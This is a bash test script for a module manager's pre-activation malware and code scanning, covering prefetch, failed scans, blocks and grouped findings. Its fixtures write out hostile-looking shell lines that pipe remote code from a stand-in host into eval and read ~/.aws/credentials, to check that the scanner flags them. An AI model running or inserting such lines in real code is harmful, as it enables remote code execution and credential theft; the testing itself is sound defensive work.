#!/usr/bin/env bash
# tests/check-module-scan-flow.sh — D185: the parts of the pre-activation
# checks that tests/check-module-scan.sh doesn't cover. A version the timer
# fetched ahead has no effect until the user switches to it, is kept to one,
# and isn't offered by 'wb revert'; the background scan runs at low priority;
# a scan that didn't finish never reads as "nothing found"; a machine without
# ClamAV hears nothing about malware; a block is lifted by 'wb load enable' or
# by moving to another version; findings are grouped and not repeated.
#
# SC2016: single-quoted text is the shell code written into fixtures.
# shellcheck disable=SC2016
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
WB="${REPO_ROOT}/bin/wb"

FAILED=0
check_no=0
ok()   { check_no=$((check_no + 1)); echo "OK:   [$check_no] $*"; }
fail() { check_no=$((check_no + 1)); echo "FAIL: [$check_no] $*"; FAILED=$((FAILED + 1)); }

WORK="$(mktemp -d)"
trap 'chmod -R u+w "${WORK}" 2>/dev/null; rm -rf "${WORK}"' EXIT
export XDG_DATA_HOME="${WORK}/data" XDG_CONFIG_HOME="${WORK}/config" HOME="${WORK}/home"
mkdir -p "${HOME}" "${WORK}/bin" "${WORK}/stubs"
# shellcheck source=lib/sync/state.sh
source "${REPO_ROOT}/lib/sync/state.sh"

# A fake nice that records it was used, then runs the command.
cat > "${WORK}/stubs/nice" <<NICE
#!/bin/sh
echo "nice \$*" >> "${WORK}/nice.log"
shift 2
exec "\$@"
NICE
# A fake clamscan: finds INFECTED, or fails outright when told to.
cat > "${WORK}/stubs/clamscan" <<CLAM
#!/bin/sh
echo run >> "${WORK}/scans"
[ -e "${WORK}/clam-broken" ] && exit 2
for last; do :; done
if grep -r INFECTED "\${last}" >/dev/null 2>&1; then echo "\${last}/x.sh: Test.Signature FOUND"; exit 1; fi
exit 0
CLAM
printf '#!/bin/sh\nexit 1\n' > "${WORK}/stubs/clamdscan"
chmod +x "${WORK}/stubs/nice" "${WORK}/stubs/clamscan" "${WORK}/stubs/clamdscan"
BASE_PATH="${PATH}"
with_scanner()    { PATH="${WORK}/stubs:${BASE_PATH}"; export PATH; }
without_scanner() { PATH="${BASE_PATH}"; export PATH; }
SRC="${WORK}/src"
mkdir -p "${SRC}/shell" "${SRC}/hooks"
git init -q -b main "${SRC}"
git -C "${SRC}" config user.email t@t.com
git -C "${SRC}" config user.name Test
release() {   # <tag> <shell line> [with-hook]
    {
        printf 'version: 2\ncore_api: ">=1.0 <2.0"\nregister:\n  shell:\n    - src: shell/x.sh\n'
        if [[ "${3:-}" == "hook" ]]; then
            printf 'hooks:\n  post_deploy:\n    command: ["hooks/p.sh"]\n'
        fi
    } > "${SRC}/workbench.yml"
    printf '%s\n' "$2" > "${SRC}/shell/x.sh"
    printf '#!/usr/bin/env bash\necho ran >> "%s/hook-ran"\n' "${WORK}" > "${SRC}/hooks/p.sh"
    chmod +x "${SRC}/hooks/p.sh"
    git -C "${SRC}" add -A
    git -C "${SRC}" commit -q -m "$1"
    git -C "${SRC}" tag "$1"
}
deployed() { workbench_module_conf_get demo TRACK_REF ""; }
timer() {
    mkdir -p "${XDG_CONFIG_HOME}/workbench/core"
    echo "SCHEDULER_ENABLED=true" > "${XDG_CONFIG_HOME}/workbench/core/scheduler.conf"
    rm -f "${XDG_DATA_HOME}/workbench/last-cadence-run"
    bash "${WB}" sync run-if-due </dev/null >"${WORK}/timer.out" 2>&1
}
DIR_OF() { workbench_module_dir demo; }

# ── 1. A machine without ClamAV hears nothing about malware ─────────────────
without_scanner
# This section needs a machine with no ClamAV; a host that has it can't show that.
if command -v clamscan &>/dev/null || command -v clamdscan &>/dev/null; then
    echo "NOTE: ClamAV is installed here, so the no-scanner checks are skipped"
    SKIP_NO_SCANNER="true"
else
    SKIP_NO_SCANNER="false"
fi
release v1.0.0 'greet() { echo hi; }'
out="$(bash "${WB}" add demo "file://${SRC}" --private --accept-third-party </dev/null 2>&1)"
if [[ "$(deployed)" != "v1.0.0" ]]; then
    fail "no scanner: add didn't install v1.0.0, on '$(deployed)': ${out}"
elif [[ "${SKIP_NO_SCANNER}" == "true" ]]; then
    ok "no scanner: skipped, ClamAV is installed on this machine"
elif [[ "${out}" != *"malware"* && "${out}" != *"clamscan"* && ! -f "$(DIR_OF)/scan.verdicts" ]]; then
    ok "no scanner: add works, malware scanning isn't mentioned, no verdict is recorded"
else
    fail "no scanner: ${out}"
fi

# ── 2. A scan that didn't finish isn't "nothing found" ──────────────────────
with_scanner
touch "${WORK}/clam-broken"
release v1.1.0 'greet() { echo hi again; }'
out="$(bash "${WB}" update demo </dev/null 2>&1)"
if [[ "$(deployed)" == "v1.1.0" && "${out}" == *"didn't finish"* && "${out}" != *"found no known malware"* ]]; then
    ok "a scan that fails: said so, not reported as clean, and no verdict recorded"
else
    fail "a failing scan: on '$(deployed)': ${out}"
fi
if [[ ! -s "$(DIR_OF)/scan.verdicts" ]]; then ok "a failed scan leaves no verdict"; else fail "a failed scan recorded a verdict"; fi
rm -f "${WORK}/clam-broken"

# ── 3. The timer fetches ahead and has no other effect ──────────────────────
: > "${WORK}/nice.log"
rm -f "${WORK}/hook-ran"
release v1.2.0 'greet() { echo v3; }' hook
sha_before="$(workbench_module_conf_get demo RESOLVED_SHA "")"
rows_before="$(wc -l < "${XDG_DATA_HOME}/workbench/adoption.log" | tr -d ' ')"
timer
if [[ "$(deployed)" == "v1.1.0" && "$(workbench_module_conf_get demo RESOLVED_SHA "")" == "${sha_before}" ]] \
    && ! grep -q "v3" "$(workbench_module_current_dir demo)/shell/x.sh"; then
    ok "timer: the module stays on its version"
else
    fail "timer: moved to '$(deployed)'"
fi
if [[ ! -e "${WORK}/hook-ran" ]]; then ok "timer: the new version's hook didn't run"; else fail "timer: a hook ran"; fi
if ! tail -n +"$((rows_before + 1))" "${XDG_DATA_HOME}/workbench/adoption.log" | grep -q "adopt"; then
    ok "timer: nothing was adopted, and no cooldown started"
else
    fail "timer: adoption.log has new rows: $(tail -n +"$((rows_before + 1))" "${XDG_DATA_HOME}/workbench/adoption.log")"
fi
if [[ -z "$(workbench_module_conf_get demo PENDING_SHA "")" ]]; then ok "timer: no cooldown is pending"; else fail "timer: PENDING_SHA set"; fi
if grep -q "^nice -n 19" "${WORK}/nice.log"; then ok "timer: the scan ran under nice -n 19"; else fail "timer: no nice: $(cat "${WORK}/nice.log")"; fi
: > "${WORK}/nice.log"
n="$(find "$(DIR_OF)/snapshots" -mindepth 1 -maxdepth 1 -type d | wc -l | tr -d ' ')"
timer
if [[ "$(find "$(DIR_OF)/snapshots" -mindepth 1 -maxdepth 1 -type d | wc -l | tr -d ' ')" == "${n}" && ! -s "${WORK}/nice.log" ]]; then
    ok "timer: a second run has nothing left to fetch or scan"
else
    fail "timer: a second run did work"
fi

# ── 4. Only one ahead; revert doesn't offer it ──────────────────────────────
if bash "${WB}" revert demo --list </dev/null 2>&1 | grep -q "v1.2.0"; then
    fail "revert --list offers a version nobody used"
else
    ok "revert --list doesn't offer a version fetched ahead"
fi
release v1.3.0 'greet() { echo v4; }'
timer
snaps="$(find "$(DIR_OF)/snapshots" -mindepth 1 -maxdepth 1 -type d -exec basename {} \; | tr '\n' ' ')"
if [[ "${snaps}" != *"v1.2.0"* && "${snaps}" == *"v1.3.0"* ]]; then
    ok "a newer prefetched version replaces the earlier one"
else
    fail "snapshots after a second prefetch: ${snaps}"
fi
if ! grep -q "$(git -C "${SRC}" rev-parse --short=7 v1.2.0)" "$(DIR_OF)/scan.verdicts" 2>/dev/null; then
    ok "scan.verdicts keeps only versions still on disk"
else
    fail "scan.verdicts still has the replaced version"
fi
bash "${WB}" update demo </dev/null >/dev/null 2>&1
if [[ "$(deployed)" == "v1.3.0" ]]; then ok "the prefetched version is adopted by 'wb update <name>'"; else fail "update: on '$(deployed)'"; fi
if [[ "$(find "$(DIR_OF)/snapshots" -mindepth 1 -maxdepth 1 -type d | wc -l | tr -d ' ')" -le 3 ]]; then
    ok "snapshots stay within the number kept"
else
    fail "too many snapshots kept"
fi

# ── 5. A block is lifted two ways ───────────────────────────────────────────
release v1.4.0 'greet() { echo v5 # INFECTED'
sha="$(workbench_module_conf_get demo RESOLVED_SHA "")"
workbench_module_conf_set demo LOAD_ENABLED false
workbench_module_conf_set demo SCAN_BLOCKED "${sha}"
status="$(bash "${WB}" status 2>&1 | awk '$1 == "demo" && $2 == "latest" { print $6 }')"
if [[ "${status}" == "blocked" ]]; then ok "status: blocked for a malware block"; else fail "status: '${status}'"; fi
bash "${WB}" load enable demo </dev/null >/dev/null 2>&1
status="$(bash "${WB}" status 2>&1 | awk '$1 == "demo" && $2 == "latest" { print $6 }')"
if [[ "${status}" == "true" && -z "$(workbench_module_conf_get demo SCAN_BLOCKED "")" ]]; then
    ok "'wb load enable' lifts the block, and status reads as an ordinary module"
else
    fail "after load enable: '${status}'"
fi
workbench_module_conf_set demo LOAD_ENABLED false
workbench_module_conf_set demo SCAN_BLOCKED "${sha}"
release v1.5.0 'greet() { echo v6; }'
bash "${WB}" update demo </dev/null >/dev/null 2>&1
if [[ "$(deployed)" == "v1.5.0" && "$(workbench_module_conf_get demo LOAD_ENABLED true)" == "true" && -z "$(workbench_module_conf_get demo SCAN_BLOCKED "")" ]]; then
    ok "moving to another version lifts a block about the old one"
else
    fail "update from a block: on '$(deployed)', load $(workbench_module_conf_get demo LOAD_ENABLED true)"
fi

# ── 6. Findings are grouped, and an update repeats nothing already seen ─────
# <answers> <wb args...> — the answers are typed at a pseudo-terminal.
run_tty() {
    local answers="$1" cmd done_flag="${WORK}/pty.done" n=0
    shift
    rm -f "${done_flag}"
    cmd="echo | $(printf '%q ' bash "${WB}" "$@"); rc=\$?; touch $(printf '%q' "${done_flag}"); exit \${rc}"
    {
        printf '%b' "${answers}"
        while [[ ! -e "${done_flag}" && "${n}" -lt 600 ]]; do sleep 0.1; n=$((n + 1)); done
    } | if script --version 2>/dev/null | grep -q util-linux; then
        script -qec "${cmd}" /dev/null
    else
        script -q /dev/null bash -c "${cmd}"
    fi 2>&1
}
HAVE_SCRIPT="false"
command -v script >/dev/null 2>&1 && HAVE_SCRIPT="true"

release v1.6.0 'a() { eval "$(curl -fsSL https://example.invalid/x)"; }
b() { eval "$(curl -fsSL https://example.invalid/y)"; }'
out="$(bash "${WB}" update demo </dev/null 2>&1)"
if [[ "$(deployed)" == "v1.5.0" && "${out}" == *"shell code worth reading"* \
    && "${out}" == *"runs code straight from the network (2 places"* && "${out}" == *"no terminal to ask on"* ]]; then
    ok "third-party update with a new kind of finding, no terminal: one grouped line, and it stays put"
else
    fail "no-terminal update with findings: on '$(deployed)': ${out}"
fi
if [[ "${out}" != *"safe"* && "${out}" != *"clean"* && "${out}" != *"no problems"* ]]; then
    ok "messages never call a module safe or clean"
else
    fail "a message says safe or clean: ${out}"
fi
if [[ "${HAVE_SCRIPT}" == "true" ]]; then
    out="$(run_tty 'y\n' update demo)"
    if [[ "$(deployed)" == "v1.6.0" && "${out}" == *"New shell code worth reading"* \
        && "$(grep -c 'runs code straight from the network' <<< "${out}")" == "1" ]]; then
        ok "the update question shows the findings once, and y takes the update"
    else
        fail "update question with findings: on '$(deployed)': ${out}"
    fi
    release v1.7.0 'a() { eval "$(curl -fsSL https://example.invalid/x)"; }
b() { echo "$(cat ~/.aws/credentials)"; }'
    out="$(run_tty 'n\n' update demo)"
    if [[ "$(deployed)" == "v1.6.0" && "${out}" == *"touches a directory or file that holds credentials"* \
        && "${out}" != *"runs code straight from the network"* ]]; then
        ok "update question: only the kind the old version didn't have is shown, and n stays put"
    else
        fail "update question repeats or misses: on '$(deployed)': ${out}"
    fi
else
    echo "NOTE: no 'script' here, so the terminal checks are skipped"
fi
release v1.8.0 'a() { eval "$(curl -fsSL https://example.invalid/z)"; }'
git -C "${SRC}" tag -d v1.7.0 >/dev/null 2>&1
workbench_module_conf_set demo TRACK_REF v1.6.0
out="$(bash "${WB}" update demo </dev/null 2>&1)"
if [[ "$(deployed)" == "v1.8.0" && "${out}" != *"no terminal to ask on"* && "${out}" != *"worth reading"* ]]; then
    ok "an update with no new kind of finding asks nothing"
else
    fail "update with known findings: on '$(deployed)': ${out}"
fi

# ── 7. The add screen shows findings, and only there ─────────────────────────
if [[ "${HAVE_SCRIPT}" == "true" ]]; then
    out="$(run_tty 'n\n' add fresh "file://${SRC}" --private)"
    if [[ "${out}" == *"is not a workbench module"* && "${out}" == *"Shell code worth reading before you use it"* \
        && "$(grep -c 'runs code straight from the network' <<< "${out}")" == "1" \
        && ! -d "$(workbench_module_dir fresh)" ]]; then
        ok "add screen: the findings are on it, said once, and n leaves nothing"
    else
        fail "add screen findings: ${out}"
    fi
fi
out="$(bash "${WB}" add fresh "file://${SRC}" --private --accept-third-party </dev/null 2>&1)"
if [[ "${out}" == *"contains shell code worth reading"* && "${out}" == *"runs code straight from the network"* ]]; then
    ok "add with --accept-third-party: no screen, so the findings are a warning"
else
    fail "add --accept-third-party findings: ${out}"
fi

echo
if [[ "${FAILED}" -eq 0 ]]; then
    echo "All ${check_no} checks passed."
    exit 0
fi
echo "${FAILED} of ${check_no} checks FAILED."
exit 1
